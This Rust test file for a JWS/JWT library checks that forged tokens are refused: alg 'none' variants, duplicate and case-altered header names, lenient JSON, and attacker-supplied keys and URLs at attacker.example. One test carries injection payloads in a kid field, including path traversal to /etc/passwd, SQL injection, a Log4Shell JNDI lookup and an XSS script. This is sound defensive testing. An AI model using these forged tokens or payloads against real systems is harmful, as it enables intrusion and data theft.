use super::base64url;

use std::error::Error;

use super::support::Mode;

use super::support::forge;

use super::support::es256;

use super::support::hs256;

use kauthnz_jose::jwk::Jwk;

use kauthnz_jose::jws::Jws;

use kauthnz_jose::jwt::Jwt;

use kauthnz_jose::key::Key;

use super::support::PAYLOAD;

use kauthnz_jose::jwa::Es256;

use kauthnz_jose::jws::Signer;

use kauthnz_jose::key::Private;

use kauthnz_jose::jws::AlgErrors;

use kauthnz_jose::jws::VerifiedJws;

use kauthnz_jose::jws::CompactErrors;

use kauthnz_jose::jws::SigningErrors;

use kauthnz_jose::jws::VerifierErrors;

use kauthnz_jose::jwt::JwtSigningErrors;

use kauthnz_jose::jwa::SigningAlgorithm;

use kauthnz_jose::jws::ExtraParamErrors;

use kauthnz_jose::jws::VerificationErrors;

use kauthnz_jose::jws::HeaderDecodingErrors;

/// The P-256 key of RFC 7518 C: the attacker's, whose public JWK it brings in the header.
const ATTACKER_X: &str = "gI0GAILBdu7T53akrFmMyGcsF3n5dO7MmwNBHKW5SV0";

const ATTACKER_Y: &str = "SLW_xSffzlPWrHEVI30DHM_4egVwt3NQqeUD7nMFpps";

const ATTACKER_D: &str = "0_NxaRPUMQoAJt50Gz8YiTr8gRTwyEaCumd-MToTmIo";

/// The public JWK of the attacker, as it brings it in the header.
fn attacker_jwk() -> String {
    format!(r#"{{"kty":"EC","crv":"P-256","x":"{ATTACKER_X}","y":"{ATTACKER_Y}"}}"#)
}

/// The private half of [`attacker_jwk`], read from its private JWK.
fn attacker() -> Result<Key<Private<Es256>>, Box<dyn Error>> {
    let jwk = format!(
        r#"{{"kty":"EC","crv":"P-256","x":"{ATTACKER_X}","y":"{ATTACKER_Y}","d":"{ATTACKER_D}"}}"#
    );

    Ok(Jwk::read_private(jwk.as_bytes())?
        .bind::<Es256>()?
        .key()
        .duplicate())
}

/// `header` as written, signed with the secret of RFC 7515 A.1 over the payload `x`.
fn forged(header: &str) -> Result<String, Box<dyn Error>> {
    forge(header.as_bytes(), b"x", &hs256()?)
}

/// What reading refuses, before any key.
fn read_error(token: &str) -> Option<CompactErrors> {
    Jws::verifier(token).compact().err()
}

/// Read and verified with the secret of RFC 7515 A.1.
fn verified(token: &str) -> Result<Option<VerifiedJws>, Box<dyn Error>> {
    let key = hs256()?;

    Ok(Jws::verifier(token)
        .compact()
        .ok()
        .and_then(|compact| compact.verify(&key).ok()))
}

/// RFC 8725 §2.1: `none` is no algorithm this library knows, in any spelling, so the reader of
/// every mode refuses it, before the signature, whether there is one or not.
#[test]
fn alg_none_is_refused_in_every_spelling_and_with_or_without_signature() {
    for alg in [
        "none",
        "None",
        "NONE",
        "nOnE",
        " none",
        "none ",
        r"none\u0000",
        "ｎone",
        "no\u{200b}ne",
        "",
    ] {
        for mode in Mode::ALL {
            let header = base64url::encode(mode.header(alg).as_bytes());

            for signature in ["", "AAAA", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"] {
                let token = match mode {
                    Mode::Compact => format!("{header}.eA.{signature}"),

                    Mode::CompactDetached | Mode::UnencodedDetached => {
                        format!("{header}..{signature}")
                    }
                };

                assert_eq!(
                    mode.read_error(&token),
                    Some(CompactErrors::Alg(AlgErrors::Unsupported)),
                    "{mode:?} {alg:?} {signature:?}"
                );
            }
        }
    }
}

/// The names of RFC 7518 §3.1, byte for byte: no other case or spelling is one of them, even
/// signed with the right key, in any mode.
#[test]
fn alg_is_case_sensitive() -> Result<(), Box<dyn Error>> {
    let key = hs256()?;

    for mode in Mode::ALL {
        for alg in ["hs256", "Hs256", "HS256 ", "HS-256", "HS_256", "ＨＳ256"] {
            let token = mode.forged(alg, |input| Ok(key.sign(input)?))?;

            assert_eq!(
                mode.read_error(&token),
                Some(CompactErrors::Alg(AlgErrors::Unsupported)),
                "{mode:?} {alg:?}"
            );
        }
    }

    Ok(())
}

/// RFC 7515 §10.12: two parsers that keep a different one of a repeated name would read two
/// headers from the same signed bytes. Refused whatever the order, also when one is written with
/// escapes, or outside the BMP as a surrogate pair: the same name once decoded (§10.13).
#[test]
fn duplicate_members_are_refused_whatever_their_order_or_spelling() -> Result<(), Box<dyn Error>> {
    for header in [
        r#"{"alg":"none","alg":"HS256"}"#,
        r#"{"alg":"HS256","alg":"none"}"#,
        r#"{"alg":"HS256","alg":"HS256"}"#,
        r#"{"alg":"HS256","\u0061lg":"none"}"#,
        r#"{"\u0061\u006c\u0067":"none","alg":"HS256"}"#,
        r#"{"alg":"HS256","kid":"a","kid":"b"}"#,
        r#"{"alg":"HS256","typ":"JWT","typ":"at+jwt"}"#,
        "{\"alg\":\"HS256\",\"\\uD834\\uDD1E\":1,\"\u{1d11e}\":2}",
    ] {
        assert_eq!(
            read_error(&forged(header)?),
            Some(CompactErrors::HeaderDecoding(
                HeaderDecodingErrors::DuplicateParams
            )),
            "{header}"
        );
    }

    Ok(())
}

/// RFC 8725 §3.1 and §3.10, and the key in the header of CVE-2018-0114: the attacker brings its
/// key, or where to fetch one, and signs with it. None of it is used: the key is the caller's, and
/// the same header signed with it is only data.
#[test]
fn keys_and_urls_in_the_header_do_not_choose_the_key() -> Result<(), Box<dyn Error>> {
    let key = es256()?.public();

    for member in [
        format!(r#""jwk":{}"#, attacker_jwk()),
        r#""jku":"https://attacker.example/jwks.json""#.to_owned(),
        r#""x5u":"https://attacker.example/cert.pem""#.to_owned(),
        r#""x5c":["MIIB"]"#.to_owned(),
        r#""x5t":"AAAAAAAAAAAAAAAAAAAAAAAAAAA""#.to_owned(),
        r#""x5t#S256":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA""#.to_owned(),
        r#""kid":"attacker""#.to_owned(),
    ] {
        let header = format!(r#"{{"alg":"ES256",{member}}}"#);

        let verify = |token: &str| -> Result<_, Box<dyn Error>> {
            Ok(Jws::verifier(token).compact()?.verify(&key))
        };

        assert_eq!(
            verify(&forge(header.as_bytes(), b"x", &attacker()?)?)?.err(),
            Some(VerificationErrors::Verifier(
                VerifierErrors::InvalidSignature
            )),
            "{member}"
        );

        assert!(
            verify(&forge(header.as_bytes(), b"x", &es256()?)?)?.is_ok(),
            "{member}"
        );
    }

    Ok(())
}

/// RFC 8725 §3.10: a `kid` made to inject is only the text that was signed, and nothing here acts
/// on it. One with a NUL or a line break is not even read: the rules of the `kid` of a JWK.
#[test]
fn a_kid_is_data_and_nothing_else() -> Result<(), Box<dyn Error>> {
    for kid in [
        "../../../etc/passwd",
        "' OR '1'='1' --",
        "${jndi:ldap://attacker.example/a}",
        "<script>alert(1)</script>",
    ] {
        let jws = verified(&forged(&format!(r#"{{"alg":"HS256","kid":"{kid}"}}"#))?)?
            .ok_or("verifies")?;

        assert_eq!(jws.header().kid(), Some(kid));
    }

    Ok(())
}

/// `zip` belongs to a JWE (RFC 7516 §4.1.3) and means nothing in a JWS: nothing is decompressed,
/// so no decompression bomb, and the payload is the bytes that were signed.
#[test]
fn a_jwe_member_in_a_jws_is_data_and_nothing_is_decompressed() -> Result<(), Box<dyn Error>> {
    let deflated = [
        0x78, 0x9c, 0x4b, 0x4c, 0x4a, 0x06, 0x00, 0x02, 0x4d, 0x01, 0x27,
    ];

    let token = forge(
        br#"{"alg":"HS256","zip":"DEF","enc":"A256GCM"}"#,
        &deflated,
        &hs256()?,
    )?;

    assert_eq!(
        verified(&token)?.ok_or("verifies")?.payload().as_bytes(),
        deflated
    );

    Ok(())
}

/// RFC 7515 §10.12: what is not JSON text MUST be rejected in its entirety. The cases the JSON
/// reader of this crate does not already test: what lenient parsers take.
#[test]
fn json_that_is_not_strict_is_refused() -> Result<(), Box<dyn Error>> {
    let cases: [(&str, &[u8]); 25] = [
        ("byte order mark", b"\xef\xbb\xbf{\"alg\":\"HS256\"}"),
        ("trailing comma", br#"{"alg":"HS256",}"#),
        ("comment", br#"{"alg":"HS256"/*x*/}"#),
        ("single quotes", b"{'alg':'HS256'}"),
        ("unquoted name", b"{alg:\"HS256\"}"),
        ("a name that is not a string", br#"{1:"HS256"}"#),
        ("only whitespace", b"   "),
        ("NaN", br#"{"alg":"HS256","x":NaN}"#),
        ("Infinity", br#"{"alg":"HS256","x":Infinity}"#),
        ("leading zero", br#"{"alg":"HS256","x":01}"#),
        ("plus sign", br#"{"alg":"HS256","x":+1}"#),
        ("no integer part", br#"{"alg":"HS256","x":.5}"#),
        ("no fraction digits", br#"{"alg":"HS256","x":1.}"#),
        ("no exponent digits", br#"{"alg":"HS256","x":1e}"#),
        ("hexadecimal", br#"{"alg":"HS256","x":0x10}"#),
        ("raw tab in a string", b"{\"alg\":\"HS256\",\"x\":\"a\tb\"}"),
        (
            "escape that does not exist",
            br#"{"alg":"HS256","x":"\x41"}"#,
        ),
        ("escaped single quote", br#"{"alg":"HS256","x":"\'"}"#),
        ("short unicode escape", br#"{"alg":"HS256","x":"\u12"}"#),
        ("unicode escape not hex", br#"{"alg":"HS256","x":"\u12G4"}"#),
        ("missing comma", br#"{"alg":"HS256" "x":1}"#),
        ("missing colon", br#"{"alg" "HS256"}"#),
        ("two commas", br#"{"alg":"HS256",,"x":1}"#),
        ("truncated literal", br#"{"alg":"HS256","x":nul}"#),
        ("literal in capitals", br#"{"alg":"HS256","x":TRUE}"#),
    ];

    for (name, header) in cases {
        assert_eq!(
            read_error(&forge(header, b"x", &hs256()?)?),
            Some(CompactErrors::HeaderDecoding(HeaderDecodingErrors::NotJson)),
            "{name}"
        );
    }

    Ok(())
}

/// RFC 8725 §2.6 and §3.7: older JSON allowed UTF-16 and UTF-32, and one token could be read two
/// ways. Only UTF-8 is read: the same text in another encoding is not a header.
#[test]
fn a_header_in_utf16_or_utf32_is_refused() -> Result<(), Box<dyn Error>> {
    let text = r#"{"alg":"HS256"}"#;

    let utf16_le: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();

    let utf16_be: Vec<u8> = text.encode_utf16().flat_map(u16::to_be_bytes).collect();

    let utf32_le: Vec<u8> = text
        .chars()
        .flat_map(|c| u32::from(c).to_le_bytes())
        .collect();

    let utf32_be: Vec<u8> = text
        .chars()
        .flat_map(|c| u32::from(c).to_be_bytes())
        .collect();

    for (name, header) in [
        ("UTF-16 LE", utf16_le.clone()),
        ("UTF-16 BE", utf16_be.clone()),
        ("UTF-32 LE", utf32_le.clone()),
        ("UTF-32 BE", utf32_be),
        (
            "UTF-16 LE with BOM",
            [&[0xff, 0xfe][..], &utf16_le].concat(),
        ),
        (
            "UTF-16 BE with BOM",
            [&[0xfe, 0xff][..], &utf16_be].concat(),
        ),
        (
            "UTF-32 LE with BOM",
            [&[0xff, 0xfe, 0, 0][..], &utf32_le].concat(),
        ),
    ] {
        assert_eq!(
            read_error(&forge(&header, b"x", &hs256()?)?),
            Some(CompactErrors::HeaderDecoding(HeaderDecodingErrors::NotJson)),
            "{name}"
        );
    }

    Ok(())
}

/// RFC 8259 §2 allows whitespace around a JSON text: not the extra characters RFC 7515 §10.12
/// refuses. It is the same header, and signed with the rest.
#[test]
fn whitespace_around_the_json_text_is_not_malformed() -> Result<(), Box<dyn Error>> {
    for header in [
        " {\"alg\":\"HS256\"}",
        "{\"alg\":\"HS256\"} ",
        "\n{\"alg\":\"HS256\"}\r\n",
        "\t{ \"alg\" : \"HS256\" }\t",
    ] {
        assert!(verified(&forged(header)?)?.is_some(), "{header:?}");
    }

    Ok(())
}

/// RFC 7515 §10.13: names are compared verbatim once the escapes are processed. An escaped `alg`
/// is `alg`; `ALG`, `Alg`, `al\u0047` and `alg ` are other names, so `alg` is missing, and next to
/// `alg` they are only data.
#[test]
fn names_are_compared_verbatim_after_the_escapes_are_processed() -> Result<(), Box<dyn Error>> {
    for header in [
        r#"{"\u0061lg":"HS256"}"#,
        r#"{"al\u0067":"HS256"}"#,
        r#"{"\u0061\u006c\u0067":"HS256"}"#,
    ] {
        assert!(verified(&forged(header)?)?.is_some(), "{header}");
    }

    for header in [
        r#"{"ALG":"HS256"}"#,
        r#"{"Alg":"HS256"}"#,
        r#"{"al\u0047":"HS256"}"#,
        r#"{"alg ":"HS256"}"#,
    ] {
        assert_eq!(
            read_error(&forged(header)?),
            Some(CompactErrors::Alg(AlgErrors::Missing)),
            "{header}"
        );
    }

    let jws = verified(&forged(
        r#"{"alg":"HS256","ALG":"none","Alg":"none","al\u0047":"none"}"#,
    )?)?
    .ok_or("verifies")?;

    assert_eq!(jws.header().alg(), SigningAlgorithm::Hs256);

    assert_eq!(jws.header().extra().len(), 3);

    Ok(())
}

/// Verbatim is without normalization: `é` (U+00E9) and `e` with U+0301 look the same and are two
/// names.
#[test]
fn names_that_are_canonically_equivalent_are_still_two_names() -> Result<(), Box<dyn Error>> {
    let jws = verified(&forged(r#"{"alg":"HS256","\u00e9":1,"e\u0301":2}"#)?)?.ok_or("verifies")?;

    assert_eq!(jws.header().extra().len(), 2);

    Ok(())
}

/// Accepted or refused, never a panic.
#[test]
fn numbers_that_are_huge_do_not_panic() -> Result<(), Box<dyn Error>> {
    for number in [
        "1e999999",
        "-1e999999",
        "123456789012345678901234567890",
        "0.0000000000001",
        "-0",
    ] {
        let _ = verified(&forged(&format!(r#"{{"alg":"HS256","x":{number}}}"#))?)?;
    }

    Ok(())
}

/// RFC 7515 §10.12: a parameter of your own can't take a name registered for JWS (RFC 7515 §4.1),
/// `b64` (RFC 7797 §3) or one of JWE and JWA (RFC 7516 §4.1, RFC 7518 §4.6.1, §4.7.1, §4.8.1). If
/// it could, the header would carry two `alg`, or a `b64` or `crit` its signer never meant, and a
/// receiver that keeps the last of a repeated name would read the one injected. Refused when
/// signing, critical or not, in every mode and as a JWT.
#[test]
fn a_registered_name_is_never_signed_as_a_parameter_of_your_own() -> Result<(), Box<dyn Error>> {
    let key = hs256()?;

    for name in [
        "alg", "jku", "jwk", "kid", "x5u", "x5c", "x5t", "x5t#S256", "typ", "cty", "crit", "b64",
        "enc", "zip", "epk", "apu", "apv", "iv", "tag", "p2s", "p2c",
    ] {
        let reserved = SigningErrors::ExtraParam(ExtraParamErrors::Reserved(name));

        let jws = Jws::signer;

        for (signed, how) in [
            (
                jws()
                    .compact()
                    .headers()
                    .param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "compact",
            ),
            (
                jws()
                    .compact()
                    .headers()
                    .critical_param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "compact, critical",
            ),
            (
                jws()
                    .compact_detached()
                    .headers()
                    .param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "compact detached",
            ),
            (
                jws()
                    .compact_detached()
                    .headers()
                    .critical_param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "compact detached, critical",
            ),
            (
                jws()
                    .unencoded_detached()
                    .headers()
                    .param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "unencoded detached",
            ),
            (
                jws()
                    .unencoded_detached()
                    .headers()
                    .critical_param(name, "none")
                    .payload(PAYLOAD)
                    .sign(&key),
                "unencoded detached, critical",
            ),
        ] {
            assert_eq!(signed, Err(reserved), "{name} {how}");
        }

        for (signed, how) in [
            (
                Jwt::signer()
                    .headers()
                    .param(name, "none")
                    .claims()
                    .sign(&key),
                "JWT",
            ),
            (
                Jwt::signer()
                    .headers()
                    .critical_param(name, "none")
                    .claims()
                    .sign(&key),
                "JWT, critical",
            ),
        ] {
            assert_eq!(
                signed,
                Err(JwtSigningErrors::Token(reserved)),
                "{name} {how}"
            );
        }
    }

    Ok(())
}

/// RFC 8725bis §2.10 and §3.13: `p2c` and `p2s` belong to PBES2 in a JWE (RFC 7518 §4.8.1) and mean
/// nothing in a JWS. The largest count is only data: no hash is iterated, and the token verifies.
#[test]
fn pbes2_members_in_a_jws_are_data_and_nothing_is_iterated() -> Result<(), Box<dyn Error>> {
    let jws = verified(&forged(
        r#"{"alg":"HS256","p2c":4294967295,"p2s":"AAAAAAAAAAAAAAAAAAAAAA"}"#,
    )?)?
    .ok_or("verifies")?;

    assert_eq!(jws.header().extra().len(), 2);

    Ok(())
}
